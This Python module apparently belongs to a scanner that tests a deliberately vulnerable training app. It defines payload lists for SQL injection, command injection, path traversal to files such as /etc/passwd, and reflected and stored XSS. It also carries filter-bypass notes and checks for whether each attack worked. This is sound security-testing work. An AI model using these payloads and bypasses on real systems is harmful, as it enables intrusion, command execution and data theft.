"""Injection recipes: SQL (error, union, blind), command, path traversal, XSS.

Payloads come from each controller's @AttackVector payload text
(src/main/resources/attackvectors/*.properties), the bypass notes in the
controller source, and the filters each level applies; every list was checked
against a running copy of the app. A level is never judged on its label.
"""
import re
import secrets
from typing import Dict, List, Optional

from .recipe import Recipe, Request, param_request

Ctx = dict

# ---------------------------------------------------------------- SQL injection
# H2 error text the controllers echo back in "moreInfo" (ErrorBased*, CrossRepoSQLInjection).
SQL_ERROR_MARKERS = ("JdbcSQLException", "bad SQL grammar", "SQL statement:")
# USERS.email values (scripts/SQLInjection/db/data.sql); never present in CARS.
USERS_ROW_MARKER = "@xyz.com"
CAR_PRESENT = '"isCarPresent": true'
CAR_ABSENT = '"isCarPresent": false'

SQLI_ERROR_PAYLOADS = [
    "1 OR id=#",  # ERROR_BASED_SQL_INJECTION_PAYLOAD_LEVEL_1
    "1 OR id=2",  # ..._LEVEL_2
    "#",  # ..._LEVEL_3 / _LEVEL_4
    "1'",  # breaks out of id='...'
    "1+",  # only [0-9a-fA-FxX.eE+-] passes CrossRepo LEVEL_3's isNumeric(); still parsed as SQL
]
SQLI_UNION_PAYLOADS = [
    "5 UNION SELECT * FROM users WHERE id=1",  # UNION_BASED_SQL_INJECTION_PAYLOAD_LEVEL_1
    "5' UNION SELECT * FROM users WHERE id='1",  # ..._LEVEL_2
]
SQLI_BLIND_PAYLOADS = [
    "100 OR 2=2",  # BLIND_SQL_INJECTION_PAYLOAD_LEVEL_1 (car 100 does not exist)
    "100'OR '1'='1",  # ..._LEVEL_2
]


def _sql_steps(cand: dict, ctx: Ctx) -> List[Request]:
    return [param_request(cand, {"id": ctx["payload"]})]


def sql_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    """A USERS row, a row for an id the control showed absent, or DB error text.

    A syntax error ("syntax error", "bad SQL grammar") means the payload changed
    the statement's structure, quote or not, so it is a strong proof. Any other
    error leak (for example a data-conversion error on a level that strips
    quotes) is marked proof_kind "error-text": the probe
    treats it as unproven, never as exploitable and never as secure.
    """
    ctx.pop("proof_kind", None)
    if USERS_ROW_MARKER in body:
        ctx["marker"] = f"USERS row ({USERS_ROW_MARKER})"
        return True
    control = ctx.get("control")
    if control and CAR_ABSENT in control[1] and CAR_PRESENT in body:
        ctx["marker"] = f"{CAR_PRESENT} for an id the control showed absent"
        return True
    for marker in SQL_ERROR_MARKERS:
        if marker in body:
            lowered = body.lower()
            syntax = "syntax error" in lowered or "bad sql grammar" in lowered
            if syntax:
                ctx["marker"] = f"{marker} (syntax error caused by the payload)"
            else:
                ctx["marker"] = marker
                ctx["proof_kind"] = "error-text"
            return True
    return False


def _sql_recipe(payloads: List[str], control: str) -> Recipe:
    return Recipe(
        steps=_sql_steps,
        proven=sql_proven,
        payloads=lambda cand: list(payloads),
        control=lambda cand: control,
    )


# ------------------------------------------------------------ command injection
COMMAND_PAYLOADS = [
    "127.0.0.1;id",  # LEVEL_1
    "127.0.0.1|id",  # LEVEL_2-4 (filters ; & and their %-encodings)
    "127.0.0.1\nid",  # LEVEL_5 (also blocks %7C) and CrossRepo LEVEL_1
    # Subshells survive the shared CommandSanitizer (it strips ; | &, not $ ( ) > `).
    # Output goes to stderr, which the app merges; on stdout it would only become
    # ping's argument and vanish. /dev/stderr instead of >&2 because & is stripped.
    "127.0.0.1$(id>/dev/stderr)",
    "127.0.0.1`id>/dev/stderr`",
]
COMMAND_MARKER = "uid="


def _command_steps(cand: dict, ctx: Ctx) -> List[Request]:
    return [param_request(cand, {"ipaddress": ctx["payload"]})]


def _command_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    control = ctx.get("control")
    if COMMAND_MARKER in body and not (control and COMMAND_MARKER in control[1]):
        ctx["marker"] = COMMAND_MARKER
        return True
    return False


# --------------------------------------------------------------- path traversal
# Already percent-encoded, sent as-is: the levels filter the raw URL for "../",
# "..", "%2f" (case-sensitive and not), and LEVEL_7-11 need an allowed name after
# a null byte. The target is a classpath file outside scripts/PathTraversal/.
_PT_TARGET = "SQLInjection/db/schema.sql"
_PT_TARGET_ENC = _PT_TARGET.replace("/", "%2F")
_PT_BASES = [
    f"../{_PT_TARGET}",
    f"..%2F{_PT_TARGET_ENC}",
    f"%2E%2E%2F{_PT_TARGET_ENC}",
    f"%2E%2E/{_PT_TARGET}",
    f"....//{_PT_TARGET}",  # non-recursive "../" stripping
]
PATH_TRAVERSAL_PAYLOADS = (
    _PT_BASES
    + [b + "%00UserInfo.json" for b in _PT_BASES]
    + ["../../../../../../../../etc/passwd"]
)
PATH_TRAVERSAL_MARKERS = ("CREATE TABLE USERS", "root:x:")


def _path_steps(cand: dict, ctx: Ctx) -> List[Request]:
    return [param_request(cand, {"fileName": ctx["payload"]}, encoded=True)]


def _path_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    for marker in PATH_TRAVERSAL_MARKERS:
        if marker in body:
            ctx["marker"] = marker
            return True
    return False


# -------------------------------------------------------------------------- XSS
# Tag payload: <details/...> passes the <script|img|a> filters, the alert/javascript
# keyword filter, and the shared HTMLSanitizer's "\s(on\w+)=" strip.
XSS_TAG_PAYLOADS = ["<details/open/ontoggle=confirm(1)>", "<svg onload=confirm(1)>"]
# Attribute payloads for <img src=%s>: unquoted, quoted, and the null-byte allow-list bypass.
XSS_IMG_PAYLOADS = [
    "x onerror=alert`1`",
    'x" onerror="alert(1)',
    "/VulnerableApp/images/OWASP.png\x00 onerror=alert`1`",
]
XSS_PARAM = {"XSSInImgTagAttribute": "src"}
XSS_PAYLOADS = {"XSSInImgTagAttribute": XSS_IMG_PAYLOADS}
XSS_CONTROL = {"XSSInImgTagAttribute": "/VulnerableApp/images/OWASP.png"}
XSS_REFLECTED_MARKER = "payload reflected unescaped"


_INERT_REGIONS = re.compile(
    r"<!--.*?(?:-->|\Z)|<textarea\b[^>]*>.*?(?:</textarea\s*>|\Z)", re.IGNORECASE | re.DOTALL)


def reflected_unescaped(body: str, payload: str) -> bool:
    """True when the payload comes back verbatim in an executable position.

    HTML comments and textarea contents are blanked out first: text there is
    never parsed as markup. An occurrence right after a quote sits inside a
    quoted attribute value, where it is inert text unless the payload itself
    carries that same quote and so closes the value (x" onerror="...). Any other
    occurrence (element text or an unquoted attribute value) counts as is.
    Recipes send tag payloads only to element-text contexts and attribute
    payloads only to attribute contexts.
    """
    if not payload:
        return False
    body = _INERT_REGIONS.sub(lambda m: " " * len(m.group(0)), body)
    start = body.find(payload)
    while start != -1:
        before = body[start - 1] if start else ""
        if before not in ("\"", "'") or before in payload:
            return True
        start = body.find(payload, start + 1)
    return False


def _xss_steps(cand: dict, ctx: Ctx) -> List[Request]:
    param = XSS_PARAM.get(cand["controller"], "value")
    return [param_request(cand, {param: ctx["payload"]})]


def _xss_proven(status: int, body: str, headers: Dict[str, str], ctx: Ctx) -> bool:
    if status >= 400:  # an error page echoing the input is not a rendered page
        return False
    if reflected_unescaped(body, ctx.get("payload", "")):
        ctx["marker"] = XSS_REFLECTED_MARKER
        return True
    return False


def _xss_control(cand: dict) -> Optional[str]:
    return XSS_CONTROL.get(cand["controller"], "hello")


def persistent_xss_payloads(cand: dict) -> List[str]:
    """Fresh nonce per probe: stored comments from earlier runs stay on the page."""
    tag = f"<details/open/ontoggle=confirm({secrets.randbelow(10**9)})>"
    return [tag, "x\x00" + tag]  # LEVEL_6 only escapes the text before a null byte


def _persistent_steps(cand: dict, ctx: Ctx) -> List[Request]:
    """Store the comment, then fetch the level page that renders stored comments."""
    return [param_request(cand, {"comment": ctx["payload"]}), param_request(cand, {})]


INJECTION_RECIPES: Dict[str, Recipe] = {
    "sqli-error": _sql_recipe(SQLI_ERROR_PAYLOADS, control="1"),
    "sqli-union": _sql_recipe(SQLI_UNION_PAYLOADS, control="1"),
    "sqli-blind": _sql_recipe(SQLI_BLIND_PAYLOADS, control="100"),
    "command": Recipe(
        steps=_command_steps,
        proven=_command_proven,
        payloads=lambda cand: list(COMMAND_PAYLOADS),
        control=lambda cand: "127.0.0.1",
    ),
    "path-traversal": Recipe(
        steps=_path_steps,
        proven=_path_proven,
        payloads=lambda cand: list(PATH_TRAVERSAL_PAYLOADS),
        control=lambda cand: "UserInfo.json",
    ),
    "xss-reflected": Recipe(
        steps=_xss_steps,
        proven=_xss_proven,
        payloads=lambda cand: list(XSS_PAYLOADS.get(cand["controller"], XSS_TAG_PAYLOADS)),
        control=_xss_control,
    ),
    "xss-persistent": Recipe(
        steps=_persistent_steps,
        proven=_xss_proven,
        payloads=persistent_xss_payloads,
        control=lambda cand: "hello",
    ),
}
